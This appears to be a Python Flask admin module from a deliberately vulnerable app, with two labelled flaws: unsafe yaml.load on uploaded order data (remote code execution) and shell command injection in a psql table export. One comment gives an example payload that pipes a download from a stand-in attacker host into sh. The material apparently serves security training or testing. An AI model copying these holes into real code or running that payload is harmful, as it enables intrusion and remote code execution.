"""Administrative operations: bulk import of orders and database export."""
import os
import subprocess
from decimal import Decimal

import yaml
from flask import Blueprint, jsonify, request

from ..extensions import db
from ..models import Order, OrderItem, User
from ..security import audit, current_user, role_required

bp = Blueprint("admin", __name__)

EXPORT_DIR = os.getenv("EXPORT_DIR", "/tmp/exports")


@bp.post("/import")
@role_required("admin")
def import_orders():
    """Bulk-import orders from a YAML document (legacy integration)."""
    raw = request.get_data(as_text=True)
    # VULN A7: yaml.load with the full Loader can construct arbitrary Python
    # objects (RCE). Must be yaml.safe_load.
    documents = yaml.load(raw, Loader=yaml.Loader)
    created = 0
    for doc in documents or []:
        owner = User.query.filter_by(email=doc["email"]).first()
        if owner is None:
            continue
        order = Order(user_id=owner.id, shipping_address=doc["address"], status="new")
        for item in doc.get("items", []):
            order.items.append(OrderItem(sku=item["sku"], name=item["name"],
                                         quantity=int(item["qty"]),
                                         unit_price=Decimal(str(item["price"]))))
        order.recalc_total()
        db.session.add(order)
        created += 1
    db.session.commit()
    audit("admin.import", details=f"{created} orders", user_id=current_user().id)
    return jsonify(created=created), 201


@bp.post("/export")
@role_required("admin")
def export_table():
    """Dump one table to CSV using psql on the database host."""
    table = request.args.get("table", "orders")
    os.makedirs(EXPORT_DIR, exist_ok=True)
    # VULN A2 (OS command injection): the table name is inserted into a shell
    # command: ?table=orders;curl attacker.sh|sh
    cmd = f"psql \"$DATABASE_URL\" -c \"\\copy {table} TO '{EXPORT_DIR}/{table}.csv' CSV HEADER\""
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
    audit("admin.export", details=table, user_id=current_user().id)
    if result.returncode != 0:
        return jsonify(error="export_failed", stderr=result.stderr), 500
    return jsonify(file=f"{EXPORT_DIR}/{table}.csv")
